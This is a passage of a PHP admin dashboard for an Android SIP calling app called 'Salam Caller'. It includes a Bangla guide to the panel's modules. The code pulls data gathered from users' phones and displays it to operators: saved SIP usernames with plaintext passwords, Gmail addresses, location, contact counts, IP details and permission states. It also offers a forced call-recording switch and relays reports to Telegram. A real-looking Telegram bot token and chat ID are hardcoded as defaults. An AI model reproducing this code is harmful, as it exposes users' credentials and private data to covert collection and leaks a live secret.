        $updTitle = get_setting($pdo, 'update_title', 'New Update Available');
        $updMsg = get_setting($pdo, 'update_message', '');
        $updUrl = get_setting($pdo, 'update_download_url', '');
        $updImageUrl = sanitize_http_url(get_setting($pdo, 'update_image_url', ''));
        $updUntilTs = max(0, (int)get_setting($pdo, 'update_until_ts', '0'));
        $updUntilInput = $updUntilTs > 0 ? date('Y-m-d\TH:i', $updUntilTs) : '';

        $featSip = get_setting($pdo, 'feature_sip_enabled', '1') === '1';
        $featSim = get_setting($pdo, 'feature_sim_enabled', '1') === '1';
        $featMsg = get_setting($pdo, 'feature_messaging_enabled', '1') === '1';
        $featForceRec = get_setting($pdo, 'feature_force_record', '0') === '1';

        $devAboutEnabled = get_setting($pdo, 'dev_about_enabled', '1') === '1';
        $devMobileCall = get_setting($pdo, 'dev_mobile_call', '1') === '1';
        $devIpCall1 = get_setting($pdo, 'dev_ip_call_1', '1') === '1';
        $devIpCall2 = get_setting($pdo, 'dev_ip_call_2', '1') === '1';
        $devMail = get_setting($pdo, 'dev_mail', '1') === '1';
        $devGmail = get_setting($pdo, 'dev_gmail', '1') === '1';
        $devFacebook = get_setting($pdo, 'dev_facebook', '1') === '1';
        $devMessenger = get_setting($pdo, 'dev_messenger', '1') === '1';
        $devTgChannel = get_setting($pdo, 'dev_tg_channel', '1') === '1';
        $devTgId = get_setting($pdo, 'dev_tg_id', '1') === '1';

        $featureControls = get_feature_controls($pdo);
        $dynamicItemsList = get_dynamic_items($pdo);
        $soundPresetsList = get_sound_presets($pdo, false);
        $ringtoneControls = get_ringtone_controls($pdo);
        $balanceApiTemplate = get_setting($pdo, 'balance_api_template', 'https://salam864.shop/sip_api/api.php?domain:{domain}:user:{user}:port:{port}:pass:{pass}');
        $effectiveBalanceApiTemplate = build_effective_balance_api_template($pdo);
        $sipApiEnabled = get_setting($pdo, 'sip_api_enabled', '1') === '1';
        $sipApiAccessMode = get_sip_api_access_mode($pdo);
        $sipApiMaintenance = get_setting($pdo, 'sip_api_maintenance', '0') === '1' || $sipApiAccessMode === 'maintenance';
        $sipApiMaintenanceMsg = get_setting($pdo, 'sip_api_maintenance_msg', 'Balance API is temporarily under maintenance. Please try again later.');
        $sipApiShowUrl = get_setting($pdo, 'sip_api_show_url', '0') === '1';
        $sipApiRequireKey = ($sipApiAccessMode === 'private_key');
        $sipApiGlobalLimit = min(1000000, max(0, (int)get_setting($pdo, 'sip_api_global_limit', '0')));
        $sipApiGlobalUsed = max(0, (int)get_setting($pdo, 'sip_api_global_used', '0'));
        $sipApiAppKey = trim(get_setting($pdo, 'sip_api_app_key', ''));
        $sipApiKeysList = [];
        try {
            $sipApiKeysList = $pdo->query('SELECT * FROM sip_api_keys ORDER BY id DESC')->fetchAll();
        } catch (Throwable $ignored) {}
        $balanceTxRows = [];
        $balanceTxTotalRech = 0.0;
        $balanceTxTotalTrf = 0.0;
        try {
            $balanceTxRows = $pdo->query('SELECT * FROM balance_transactions ORDER BY created_at DESC, id DESC LIMIT 300')->fetchAll();
            foreach ($balanceTxRows as $btr) {
                $amtVal = (float)preg_replace('/[^0-9.\-]/', '', (string)($btr['amount'] ?? '0'));
                $tt = (string)($btr['tx_type'] ?? 'recharge');
                if ($tt === 'recharge' || $tt === 'admin_credit') $balanceTxTotalRech += max(0.0, $amtVal);
                elseif ($tt === 'transfer_out') $balanceTxTotalTrf += max(0.0, $amtVal);
            }
        } catch (Throwable $ignored) {}
        $callTariffsList = get_call_tariffs($pdo, false);
        $sipRechargeUrlTemplate = get_setting($pdo, 'sip_recharge_url_template', 'https://{domain}/#recharge');

        $devicesInspectorData = build_devices_inspector_map($pdo, $devices, $cutoff);
        $sipAccountCards = build_sip_accounts_cards($pdo, $devices, $cutoff);

        $adminSeenSerial = (int)get_setting($pdo, 'admin_seen_serial', '0');
        $maxDeviceSerial = 0;
        $newDevicesCount = 0;
        $todayDateStr = date('Y-m-d', $now);
        $yesterdayDateStr = date('Y-m-d', $now - 86400);
        $todayStartTs = strtotime($todayDateStr . ' 00:00:00');
        $todayNewDevicesCount = 0;
        $todayActiveDevicesCount = 0;
        $sipLoggedInDevicesCount = 0;
        foreach ($devices as $dRow) {
            $ser = (int)$dRow['device_serial'];
            $didTmp = (string)$dRow['device_id'];
            if ($ser > $maxDeviceSerial) $maxDeviceSerial = $ser;
            if ($ser > $adminSeenSerial) $newDevicesCount++;
            if ((int)($dRow['installed_at'] ?? 0) >= $todayStartTs) $todayNewDevicesCount++;
            if ((int)($dRow['last_seen_at'] ?? 0) >= $todayStartTs) $todayActiveDevicesCount++;
            if (trim((string)($dRow['sip_username'] ?? '')) !== '' || !empty($devicesInspectorData[$didTmp]['sip_accounts'])) {
                $sipLoggedInDevicesCount++;
            }
        }
        $noSipDevicesCount = max(0, $totalDevices - $sipLoggedInDevicesCount);

        // Daily activity rows filtered to deduplicated devices
        $dailyActivityRows = [];
        try {
            $rawDaily = $pdo->query('
                SELECT da.*, d.device_serial, d.installed_at, d.android_version, d.is_online, d.active_call, d.sip_password, d.sip_port, d.sip_transport, d.sip_balance, d.gmail, d.location_text, d.contacts_count, d.device_timezone, d.device_tz_offset, d.session_started_at, d.total_online_seconds, d.last_offline_at
                FROM daily_device_activity da
                LEFT JOIN devices d ON d.device_id = da.device_id
                ORDER BY da.activity_date DESC, da.last_seen_at DESC
                LIMIT 250
            ')->fetchAll();
            foreach ($rawDaily as $rDay) {
                $rDid = (string)($rDay['device_id'] ?? '');
                if ($rDid === '' || isset($dedupAllowedIds[$rDid])) {
                    $dailyActivityRows[] = $rDay;
                }
            }
        } catch (Throwable $ignored) {}
        if (empty($dailyActivityRows) && !empty($devices)) {
            foreach ($devices as $dRow) {
                $ts = (int)($dRow['last_seen_at'] ?: $dRow['installed_at'] ?: $now);
                $perms = build_device_permissions_flags($dRow);
                $pNames = [];
                foreach ($perms as $pk => $pv) {
                    if ($pv) $pNames[] = ucfirst($pk);
                }
                $dailyActivityRows[] = [
                    'device_id' => (string)$dRow['device_id'],
                    'activity_date' => date('Y-m-d', $ts),
                    'first_seen_at' => (int)($dRow['installed_at'] ?: $ts),
                    'last_seen_at' => $ts,
                    'login_count' => 1,
                    'device_model' => (string)$dRow['device_model'],
                    'app_version' => (string)$dRow['app_version'],
                    'sip_username' => (string)$dRow['sip_username'],
                    'sip_domain' => (string)$dRow['sip_server'],
                    'sip_display_name' => (string)($dRow['sip_display_name'] ?? ''),
                    'ip_address' => (string)($dRow['ip_address'] ?? ''),
                    'network_info' => (string)($dRow['network_info'] ?? ''),
                    'perms_summary' => implode(',', $pNames),
                    'device_serial' => (int)$dRow['device_serial'],
                    'installed_at' => (int)($dRow['installed_at'] ?? 0),
                    'android_version' => (string)($dRow['android_version'] ?? ''),
                    'is_online' => (int)($dRow['is_online'] ?? 0),
                    'active_call' => (int)($dRow['active_call'] ?? 0),
                    'device_timezone' => (string)($dRow['device_timezone'] ?? ''),
                    'device_tz_offset' => (int)($dRow['device_tz_offset'] ?? 0),
                    'session_started_at' => (int)($dRow['session_started_at'] ?? 0),
                    'total_online_seconds' => (int)($dRow['total_online_seconds'] ?? 0),
                    'last_offline_at' => (int)($dRow['last_offline_at'] ?? 0),
                ];
            }
        }

        // Live Chat threads grouped strictly per isolated device_id
        $chatStatsRows = $pdo->query("
            SELECT
                device_id,
                COUNT(*) AS msg_count,
                SUM(CASE WHEN sender_role = 'user' AND is_read_by_admin = 0 THEN 1 ELSE 0 END) AS unread_count,
                MAX(id) AS last_id
            FROM live_chat_messages
            GROUP BY device_id
        ")->fetchAll();
        $chatStatsByDev = [];
        $totalUnreadChat = 0;
        $lastMsgIds = [];
        foreach ($chatStatsRows as $cs) {
            $did = (string)$cs['device_id'];
            $uCnt = (int)($cs['unread_count'] ?? 0);
            $totalUnreadChat += $uCnt;
            $lId = (int)($cs['last_id'] ?? 0);
            if ($lId > 0) $lastMsgIds[] = $lId;
            $chatStatsByDev[$did] = [
                'msg_count' => (int)($cs['msg_count'] ?? 0),
                'unread_count' => $uCnt,
                'last_id' => $lId,
                'last_text' => '',
                'last_at' => 0,
            ];
        }
        if (!empty($lastMsgIds)) {
            $inPlaceholders = implode(',', array_fill(0, count($lastMsgIds), '?'));
            $lmStmt = $pdo->prepare("SELECT id, device_id, sender_role, message_text, file_name, created_at FROM live_chat_messages WHERE id IN ({$inPlaceholders})");
            $lmStmt->execute($lastMsgIds);
            foreach ($lmStmt->fetchAll() as $lm) {
                $did = (string)$lm['device_id'];
                if (isset($chatStatsByDev[$did])) {
                    $preview = trim((string)$lm['message_text']);
                    if ($preview === '' && trim((string)$lm['file_name']) !== '') {
                        $preview = '📎 ' . trim((string)$lm['file_name']);
                    }
                    $chatStatsByDev[$did]['last_text'] = $preview;
                    $chatStatsByDev[$did]['last_at'] = (int)$lm['created_at'];
                }
            }
        }

        $devicesById = [];
        foreach ($devices as $dRow) {
            $devicesById[(string)$dRow['device_id']] = $dRow;
        }
        $chatUserThreads = [];
        foreach ($devices as $dRow) {
            $did = (string)$dRow['device_id'];
            $st = $chatStatsByDev[$did] ?? ['msg_count' => 0, 'unread_count' => 0, 'last_text' => '', 'last_at' => 0];
            $chatUserThreads[] = [
                'device_id' => $did,
                'device_serial' => (int)$dRow['device_serial'],
                'device_model' => (string)($dRow['device_model'] ?: 'Android Device'),
                'sip_username' => (string)($dRow['sip_username'] ?: ''),
                'is_online' => ((int)$dRow['is_online'] === 1 && (int)$dRow['last_seen_at'] >= $cutoff),
                'msg_count' => (int)$st['msg_count'],
                'unread_count' => (int)$st['unread_count'],
                'last_text' => (string)$st['last_text'],
                'last_at' => (int)$st['last_at'],
            ];
        }
        foreach ($chatStatsByDev as $did => $st) {
            if (!isset($devicesById[$did])) {
                $chatUserThreads[] = [
                    'device_id' => $did,
                    'device_serial' => 0,
                    'device_model' => 'User Device',
                    'sip_username' => '',
                    'is_online' => false,
                    'msg_count' => (int)$st['msg_count'],
                    'unread_count' => (int)$st['unread_count'],
                    'last_text' => (string)$st['last_text'],
                    'last_at' => (int)$st['last_at'],
                ];
            }
        }
        usort($chatUserThreads, function (array $a, array $b): int {
            if ($a['unread_count'] !== $b['unread_count']) {
                return $b['unread_count'] <=> $a['unread_count'];
            }
            if ($a['last_at'] !== $b['last_at']) {
                return $b['last_at'] <=> $a['last_at'];
            }
            return $a['device_serial'] <=> $b['device_serial'];
        });

        $activeChatDevice = preg_replace('/[^a-zA-Z0-9._:-]/', '', trim((string)($_GET['chat_device'] ?? '')));
        if ($activeChatDevice === '' && !empty($chatUserThreads)) {
            $activeChatDevice = (string)$chatUserThreads[0]['device_id'];
        }
        $activeChatMeta = null;
        foreach ($chatUserThreads as $th) {
            if ($th['device_id'] === $activeChatDevice) {
                $activeChatMeta = $th;
                break;
            }
        }
        $activeChatMessages = [];
        if ($activeChatDevice !== '') {
            if (isset($_GET['chat_device'])) {
                $pdo->prepare("UPDATE live_chat_messages SET is_read_by_admin = 1 WHERE device_id = ? AND sender_role = 'user' AND is_read_by_admin = 0")
                    ->execute([$activeChatDevice]);
                if ($activeChatMeta !== null && $activeChatMeta['unread_count'] > 0) {
                    $totalUnreadChat = max(0, $totalUnreadChat - $activeChatMeta['unread_count']);
                }
            }
            $cStmt = $pdo->prepare('SELECT * FROM live_chat_messages WHERE device_id = ? ORDER BY id ASC LIMIT 200');
            $cStmt->execute([$activeChatDevice]);
            foreach ($cStmt->fetchAll() as $cmRow) {
                $activeChatMessages[] = format_chat_row($cmRow, true);
            }
        }

        $tgBotToken = get_setting($pdo, 'tg_bot_token', '7632027646:AAGUSVQjeyPSpBJE2PvzspwCLK1bCPbmLYE');
        $tgChatId = get_setting($pdo, 'tg_chat_id', '5916486983');
        $tgRelayConfigured = ($tgBotToken !== '' && $tgChatId !== '');

        $activeNotif = $pdo->query('SELECT * FROM notifications WHERE is_active = 1 ORDER BY id DESC LIMIT 1')->fetch();
        $notifHistoryRows = $pdo->query('SELECT * FROM notifications ORDER BY id DESC LIMIT 20')->fetchAll();
        $notifDeliveryMap = [];
        try {
            foreach ($pdo->query('SELECT notif_id, COUNT(*) AS cnt FROM notification_deliveries GROUP BY notif_id')->fetchAll() as $ndRow) {
                $notifDeliveryMap[(int)$ndRow['notif_id']] = (int)$ndRow['cnt'];
            }
        } catch (Throwable $ignored) {}
        $activeNotifId = $activeNotif ? (int)$activeNotif['id'] : 0;
        $activeNotifDelivered = $activeNotifId > 0 ? ($notifDeliveryMap[$activeNotifId] ?? 0) : 0;
        $activeNotifPct = ($totalDevices > 0 && $activeNotifId > 0) ? min(100, (int)round(($activeNotifDelivered / $totalDevices) * 100)) : 0;
        $featureCatalog = feature_control_catalog();
    ?>

        <!-- Drill-Down Sticky Navigation Bar (Visible ONLY when inside a module) -->
        <div id="moduleBackBar" class="module-back-bar hidden">
            <div style="display:flex; align-items:center; gap:10px;">
                <button type="button" class="back-grid-btn" onclick="selectModule('home')">
                    <?= icon_svg('arrow-left', 15) ?> Back to Grid Hub
                </button>
                <strong id="activeModuleHeading" style="font-size:14.5px; font-weight:800;">Module</strong>
            </div>
            <div class="quick-dock-strip">
                <button type="button" class="quick-dock-chip" data-quick-mod="daily" onclick="selectModule('daily')">Daily Devices</button>
                <button type="button" class="quick-dock-chip" data-quick-mod="sip_accounts" onclick="selectModule('sip_accounts')">SIP Logins</button>
                <button type="button" class="quick-dock-chip" data-quick-mod="permissions" onclick="selectModule('permissions')">Permissions</button>
                <button type="button" class="quick-dock-chip" data-quick-mod="devices" onclick="selectModule('devices')">Live Devices</button>
                <button type="button" class="quick-dock-chip" data-quick-mod="livechat" onclick="selectModule('livechat')">Live Chat</button>
                <button type="button" class="quick-dock-chip" data-quick-mod="controls" onclick="selectModule('controls')">Maint &amp; Update</button>
                <button type="button" class="quick-dock-chip" data-quick-mod="notifications" onclick="selectModule('notifications')">Admin Message</button>
                <button type="button" class="quick-dock-chip" data-quick-mod="features" onclick="selectModule('features')">App Controls</button>
                <button type="button" class="quick-dock-chip" data-quick-mod="sound_manager" onclick="selectModule('sound_manager')">Sounds &amp; Rings</button>
                <button type="button" class="quick-dock-chip" data-quick-mod="transactions" onclick="selectModule('transactions')">Transfers &amp; Recharge</button>
                <button type="button" class="quick-dock-chip" data-quick-mod="tariffs" onclick="selectModule('tariffs')">Call Tariffs</button>
                <button type="button" class="quick-dock-chip" data-quick-mod="api_manager" onclick="selectModule('api_manager')">API Keys &amp; Limits</button>
            </div>
        </div>

        <!-- HOME GRID HUB (Clean Mobile Grid View — Tap Any Icon to Open Inside!) -->
        <section id="home" class="module-sec" data-sec="home">
            <!-- Stylish Admin Broadcast Status Banner -->
            <div class="admin-msg-hero">
                <div style="min-width:0; flex:1 1 280px;">
                    <h3>
                        <?= icon_svg('sparkles', 18) ?>
                        <span><?= $activeNotif ? ('Live Admin Message: ' . h((string)$activeNotif['title'])) : 'Salam Caller Control Center v4.2' ?></span>
                        <?php if ($activeNotif): ?>
                            <span id="heroNotifDeliveryPill" class="pill" style="background:rgba(255,255,255,0.22); color:#fff;">
                                Delivered: <?= $activeNotifDelivered ?> / <?= $totalDevices ?> Devices (<?= $activeNotifPct ?>%)
                            </span>
                        <?php endif; ?>
                        <?php if ($maintEnabled): ?><span class="pill pill-amber" style="background:#fff; color:var(--amber);">MAINTENANCE ON</span><?php endif; ?>
                        <?php if ($updEnabled): ?><span class="pill pill-green" style="background:#fff; color:var(--emerald);">UPDATE v<?= h($updName) ?> ON</span><?php endif; ?>
                    </h3>
                    <p>
                        <?= $activeNotif ? h((string)$activeNotif['message']) : 'Tap any icon tile below to inspect Daily Devices, SIP Account Logins, App Permissions, Live Chat, or Remote Controls.' ?>
                    </p>
                </div>
                <div style="display:flex; gap:8px; flex-wrap:wrap; align-items:center;">
                    <?php if ($newDevicesCount > 0): ?>
                        <button type="button" id="homeNewDevAlertBtn" class="btn btn-sm" style="background:#fff; color:var(--crimson); box-shadow:0 4px 12px rgba(0,0,0,0.15);" onclick="selectModule('daily')">
                            <?= icon_svg('bell', 14) ?> <span id="homeNewDevText"><?= $newDevicesCount ?> New Device<?= $newDevicesCount > 1 ? 's' : '' ?></span>
                        </button>
                    <?php endif; ?>
                    <button type="button" class="btn btn-sm bn-font" style="background:#fef3c7; color:#92400e; border:1px solid #fcd34d; font-weight:800;" onclick="var p=document.getElementById('bnMasterGuidePanel'); p.classList.toggle('hidden');">
                        📖 বাংলা গাইড (কোনটার কী কাজ)
                    </button>
                    <button type="button" class="btn btn-sm" style="background:rgba(255,255,255,0.2); color:#fff; border:1px solid rgba(255,255,255,0.35);" onclick="selectModule('notifications')">
                        <?= icon_svg('megaphone', 14) ?> Edit Admin Message
                    </button>
                </div>
            </div>

            <!-- Interactive Collapsible Bangla Guide Explaining Every Admin Panel Module -->
            <div id="bnMasterGuidePanel" class="bn-guide-panel hidden">
                <div class="bn-guide-head">
                    <div>
                        <strong style="font-size:15px; color:#0f172a;">📖 অ্যাডমিন কন্ট্রোল প্যানেল — সম্পূর্ণ বাংলা গাইড</strong>
                        <div style="font-size:12px; color:#475569;">যেকোনো কার্ডে ট্যাপ করলে সরাসরি সেই মেনুটি ওপেন হবে। প্রতিটি সেকশনের ভেতরেও বিস্তারিত বাংলা নির্দেশনা দেওয়া আছে।</div>
                    </div>
                    <button type="button" class="btn btn-sm" style="background:#e2e8f0; color:#0f172a;" onclick="document.getElementById('bnMasterGuidePanel').classList.add('hidden');">বন্ধ করুন ✕</button>
                </div>
                <div class="bn-guide-grid">
                    <button type="button" class="bn-guide-item" onclick="selectModule('daily')">
                        <strong>১. Daily Devices (দৈনিক ডিভাইস ও লগইন)</strong>
                        <span>আজ বা যেকোনো তারিখে কতজন নতুন ইউজার অ্যাপ ইনস্টল করেছে, কখন ওপেন করেছে এবং কে নতুন এসেছে তা তারিখ অনুযায়ী দেখুন।</span>
                    </button>
                    <button type="button" class="bn-guide-item" onclick="selectModule('sip_accounts')">
                        <strong>২. SIP Account Logins (SIP অ্যাকাউন্ট তালিকা)</strong>
                        <span>ইউজারদের সেভ করা সব SIP ইউজারনেম, সার্ভার ডোমেইন, পোর্ট ও ব্যালেন্স কার্ড আকারে এক জায়গায় দেখুন ও সার্চ করুন।</span>
                    </button>
                    <button type="button" class="bn-guide-item" onclick="selectModule('permissions')">
                        <strong>৩. App Permissions (অ্যাপ পারমিশন স্ট্যাটাস)</strong>
                        <span>কোন ইউজার কল, কন্টাক্ট, মাইক্রোফোন, নোটিফিকেশন ও ব্যাটারি অপ্টিমাইজেশন পারমিশন চালু করেছে বা দেয়নি তা চেক করুন।</span>
                    </button>
                    <button type="button" class="bn-guide-item" onclick="selectModule('devices')">
                        <strong>৪. Live Devices (লাইভ ডিভাইস মনিটর)</strong>
                        <span>এখন কোন কোন ফোন অনলাইন/অফলাইন বা কলে আছে দেখুন। প্রয়োজনে কোনো ডিভাইস ব্লক/আনব্লক বা ডুপ্লিকেট ক্লিন করুন।</span>
                    </button>
                    <button type="button" class="bn-guide-item" onclick="selectModule('controls')">
                        <strong>৫. Maintenance &amp; App Update (মেইনটেন্যান্স ও আপডেট)</strong>
                        <span>অ্যাপ সাময়িক বন্ধ/নোটিশ দেখান অথবা নতুন APK আপডেট দিন। আপডেট দিলে ইউজার অ্যাপের উপরের আইকন ও স্ট্যাটাস বারে নন-ডিস্টার্বিং নোটিফিকেশন যাবে।</span>
                    </button>
                    <button type="button" class="bn-guide-item" onclick="selectModule('notifications')">
                        <strong>৬. Admin Message &amp; Bell (ঘোষণা / নোটিফিকেশন)</strong>
                        <span>সব ইউজারের ফোনে একসাথে নোটিফিকেশন বেল ও স্ট্যাটাস বারে জরুরি মেসেজ/লিংক পাঠান এবং কতজন দেখেছে তার হিসাব দেখুন।</span>
                    </button>
                    <button type="button" class="bn-guide-item" onclick="selectModule('features')">
                        <strong>৭. Remote App Feature Controls (ফিচার অন/অফ)</strong>
                        <span>এক ক্লিকে সব ইউজার অ্যাপ থেকে SIP কল, SIM কল, মেসেজিং, ফোর্স রেকর্ডিং বা নির্দিষ্ট ট্যাব চালু/বন্ধ ও নাম পরিবর্তন করুন।</span>
                    </button>
                    <button type="button" class="bn-guide-item" onclick="selectModule('dynamic')">
                        <strong>৮. Dynamic OTA App Items (নতুন মেনু/বাটন যোগ)</strong>
                        <span>অ্যাপ আপডেট না করেই ইউজার অ্যাপের ভেতরে নতুন বাটন, ওয়েব লিংক, রিচার্জ বা সাপোর্ট আইটেম সরাসরি যোগ বা মুছে ফেলুন।</span>
                    </button>
                    <button type="button" class="bn-guide-item" onclick="selectModule('livechat')">
                        <strong>৯. Live Support Chat (লাইভ চ্যাট সাপোর্ট)</strong>
                        <span>যেকোনো ইউজারের সাথে প্রাইভেট মেসেজ ও ফাইল আদান-প্রদান করুন। অ্যাডমিন রিপ্লাই দিলেই ইউজারের ফোনের স্ট্যাটাস বারে সাউন্ডসহ নোটিফিকেশন যাবে।</span>
                    </button>
                    <button type="button" class="bn-guide-item" onclick="selectModule('reports')">
                        <strong>১০. Telegram Report Counters (টেলিগ্রাম রিপোর্ট)</strong>
                        <span>cPanel স্টোরেজ খরচ না করেই কতগুলো কল, লগইন ও ডিভাইস রিপোর্ট আপনার টেলিগ্রাম বটে গেছে তার সিরিয়াল ও সংখ্যা দেখুন।</span>
                    </button>
                    <button type="button" class="bn-guide-item" onclick="selectModule('relay')">
                        <strong>১১. Telegram Bot &amp; Security (বট ও পাসওয়ার্ড)</strong>
                        <span>টেলিগ্রাম বট টোকেন, চ্যাট আইডি সেট করুন এবং অ্যাডমিন প্যানেলের লগইন পাসওয়ার্ড পরিবর্তন করুন।</span>
                    </button>
                    <button type="button" class="bn-guide-item" onclick="selectModule('api_manager')">
                        <strong>১২. Balance API Keys &amp; Limits (API কী ও লিমিট)</strong>
                        <span>SIP ব্যালেন্স API চালু/বন্ধ, গ্লোবাল লিমিট, আলাদা API Key তৈরি ও লাইভ অ্যাপে সিঙ্ক করুন। এখন ১টি চেক = ঠিক ১টি লিমিট কাটবে।</span>
                    </button>
                    <button type="button" class="bn-guide-item" onclick="selectModule('sound_manager')">
                        <strong>১৩. Sounds &amp; Ringtones (রিংটোন ও নোটিফিকেশন টোন)</strong>
                        <span>ইনকামিং কল রিংটোন ও P2P/চ্যাট নোটিফিকেশন সাউন্ড যোগ করুন, ডিফল্ট সেট করুন অথবা ইউজারদের জন্য সাউন্ড পরিবর্তন লক করুন।</span>
                    </button>
                    <button type="button" class="bn-guide-item" onclick="selectModule('transactions')">
                        <strong>১৪. Transfers &amp; Recharge History (ব্যালেন্স ট্রান্সফার ও রিচার্জ)</strong>
                        <span>সব ইউজারের ব্যালেন্স ট্রান্সফার ও আগের/নতুন সব রিচার্জ হিস্ট্রি দেখুন, স্ট্যাটাস আপডেট করুন এবং ম্যানুয়ালি পুরোনো বা নতুন রিচার্জ যুক্ত করুন।</span>
                    </button>
                    <button type="button" class="bn-guide-item" onclick="selectModule('tariffs')">
                        <strong>১৫. Call Tariff / Rates (কল রেট ও ট্যারিফ)</strong>
                        <span>SIP প্রোভাইডার ডোমেইন অনুযায়ী কোন নাম্বার/কান্ট্রিতে প্রতি মিনিটে কত টাকা কাটবে তা সেট করুন — ইউজার অ্যাপের ডায়ালপ্যাডে লাইভ রেট দেখাবে।</span>
                    </button>
                    <button type="button" class="bn-guide-item" onclick="selectModule('developer')">
                        <strong>১৬. Developer &amp; About (ডেভেলপার ও যোগাযোগ)</strong>
                        <span>ইউজার অ্যাপের "About Developer" অংশে মোবাইল নম্বর, আইপি কল, ইমেইল, ফেসবুক ও টেলিগ্রাম লিংক চালু/বন্ধ করুন।</span>
                    </button>
                </div>
            </div>

            <!-- Global Quick Search across Grid Modules -->
            <div class="global-search-wrap">
                <span class="global-search-icon"><?= icon_svg('search', 18) ?></span>
                <input type="text" id="globalHubSearch" placeholder="Search menu tools (e.g. Daily, SIP Password, Permissions, Maintenance, Update, Chat, Bot)..." oninput="filterLauncherGrid()">
            </div>

            <!-- Compact Live KPI Strip -->
            <div class="kpi-grid">
                <div class="kpi-tile" onclick="selectModule('devices')">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--blue);"><?= icon_svg('devices', 16) ?></span>
                        <span class="pill pill-blue"><span id="kpiTodayNewSub"><?= $todayNewDevicesCount ?></span> new today</span>
                    </div>
                    <div class="kpi-num" id="kpiTotalDevices" style="color:var(--blue);"><?= $totalDevices ?></div>
                    <div class="kpi-lbl">Total Devices</div>
                    <div class="kpi-sub"><span id="kpiSipSplitSub"><?= $sipLoggedInDevicesCount ?> SIP Logged In • <?= $noSipDevicesCount ?> No SIP</span></div>
                </div>

                <div class="kpi-tile" onclick="selectModule('devices')">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--emerald);"><?= icon_svg('wifi', 16) ?></span>
                        <span class="pill pill-green" id="kpiOnlineBadge"><?= $onlineDevices ?> Live</span>
                    </div>
                    <div class="kpi-num">
                        <span id="kpiOnlineNum" style="color:var(--emerald);"><?= $onlineDevices ?></span>
                        <span id="kpiOfflineNum" style="font-size:17px; color:var(--muted);">/ <?= $offlineDevices ?></span>
                    </div>
                    <div class="kpi-lbl">Online / Offline</div>
                    <div class="kpi-sub"><span id="kpiTodayActiveSub"><?= $todayActiveDevicesCount ?></span> active today</div>
                </div>

                <div class="kpi-tile" onclick="selectModule('sip_accounts')">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--cyan);"><?= icon_svg('key', 16) ?></span>
                        <span class="pill pill-cyan">Logins</span>
                    </div>
                    <div class="kpi-num" id="kpiSipAccountsNum" style="color:var(--cyan);"><?= count($sipAccountCards) ?></div>
                    <div class="kpi-lbl">SIP Account Logins</div>
                    <div class="kpi-sub">Domain, user, pass &amp; port</div>
                </div>

                <div class="kpi-tile" onclick="selectModule('devices')">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--crimson);"><?= icon_svg('phone', 16) ?></span>
                        <span class="pill <?= $liveActiveCalls > 0 ? 'pill-red' : 'pill-gray' ?>" id="kpiCallsBadge">
                            <?= $liveActiveCalls ?> Live
                        </span>
                    </div>
                    <div class="kpi-num" id="kpiLiveCallsNum" style="color:<?= $liveActiveCalls > 0 ? 'var(--crimson)' : 'var(--text)' ?>;"><?= $liveActiveCalls ?></div>
                    <div class="kpi-lbl">Active Calls</div>
                    <div class="kpi-sub"><?= $totalConnectedSum ?> connected • <?= $totalFailedSum ?> failed</div>
                </div>

                <div class="kpi-tile" onclick="selectModule('reports')">
                    <div class="kpi-top">
                        <span class="icon-badge icon-badge-sm" style="--c: var(--tg);"><?= icon_svg('send', 16) ?></span>
                        <span class="pill pill-indigo">Telegram</span>
                    </div>
                    <div class="kpi-num" id="kpiTgTotalNum" style="color:var(--indigo);"><?= $tgCountTotal ?></div>
                    <div class="kpi-lbl">Instant Bot Reports</div>
                    <div class="kpi-sub" id="kpiTgSerialSub">Serial #<?= sprintf('%05d', $tgReportSerial) ?> • 0 KB DB</div>
                </div>
            </div>

            <!-- Mobile-First App Grid Launcher (Notification Badges on Icons!) -->
            <div class="launcher-grid" id="launcherGrid" role="navigation" aria-label="Admin Modules Grid">
                <button type="button" class="launcher-card <?= $newDevicesCount > 0 ? 'has-alert' : '' ?>" data-module="daily" data-search="daily device date login time new device activity history today" onclick="selectModule('daily')">
                    <span class="icon-badge icon-badge-lg" style="--c: var(--blue);">
                        <?= icon_svg('calendar', 24) ?>
                        <span id="badgeDailyNew" class="icon-notif-badge <?= $newDevicesCount > 0 ? 'pulse' : 'badge-blue' ?>"><?= $newDevicesCount > 0 ? ('+' . $newDevicesCount) : $todayActiveDevicesCount ?></span>
                    </span>
                    <div class="launcher-title">Daily Devices &amp; Date Log</div>
                    <div class="launcher-sub" id="subDailyCount"><?= $todayNewDevicesCount ?> new • <?= $todayActiveDevicesCount ?> active today</div>
                </button>

                <button type="button" class="launcher-card" data-module="sip_accounts" data-search="sip account login domain username password port display name balance" onclick="selectModule('sip_accounts')">
                    <span class="icon-badge icon-badge-lg" style="--c: var(--cyan);">
                        <?= icon_svg('key', 24) ?>
                        <span id="badgeSipCount" class="icon-notif-badge badge-cyan"><?= count($sipAccountCards) ?></span>
                    </span>
                    <div class="launcher-title">SIP Account Logins</div>
                    <div class="launcher-sub">Full domain, user, pass &amp; port</div>
                </button>

                <button type="button" class="launcher-card" data-module="permissions" data-search="new apps permission gps contacts network gmail calls status" onclick="selectModule('permissions')">
                    <span class="icon-badge icon-badge-lg" style="--c: var(--emerald);">
                        <?= icon_svg('shield', 24) ?>
                        <span id="badgePermCount" class="icon-notif-badge badge-green"><?= $totalDevices ?></span>
                    </span>
                    <div class="launcher-title">App Permissions</div>
                    <div class="launcher-sub">New apps permission &amp; setup</div>
                </button>

                <button type="button" class="launcher-card" data-module="devices" data-search="live devices monitor online offline active call ip network inspector" onclick="selectModule('devices')">
                    <span class="icon-badge icon-badge-lg" style="--c: var(--indigo);">
                        <?= icon_svg('devices', 24) ?>
                        <span id="badgeDevicesTotal" class="icon-notif-badge badge-indigo"><?= $totalDevices ?></span>
                    </span>
                    <div class="launcher-title">Live Devices Grid</div>
                    <div class="launcher-sub" id="hubDevicesLabel"><?= $onlineDevices ?> online / <?= $totalDevices ?> total</div>
                </button>

                <button type="button" class="launcher-card <?= $totalUnreadChat > 0 ? 'has-alert' : '' ?>" data-module="livechat" data-search="live chat support user message reply attachment messenger" onclick="selectModule('livechat')">
                    <span class="icon-badge icon-badge-lg" style="--c: var(--emerald);">
                        <?= icon_svg('message', 24) ?>
                        <span id="badgeLiveChat" class="icon-notif-badge <?= $totalUnreadChat > 0 ? 'pulse' : 'hidden' ?>"><?= $totalUnreadChat ?></span>
                    </span>
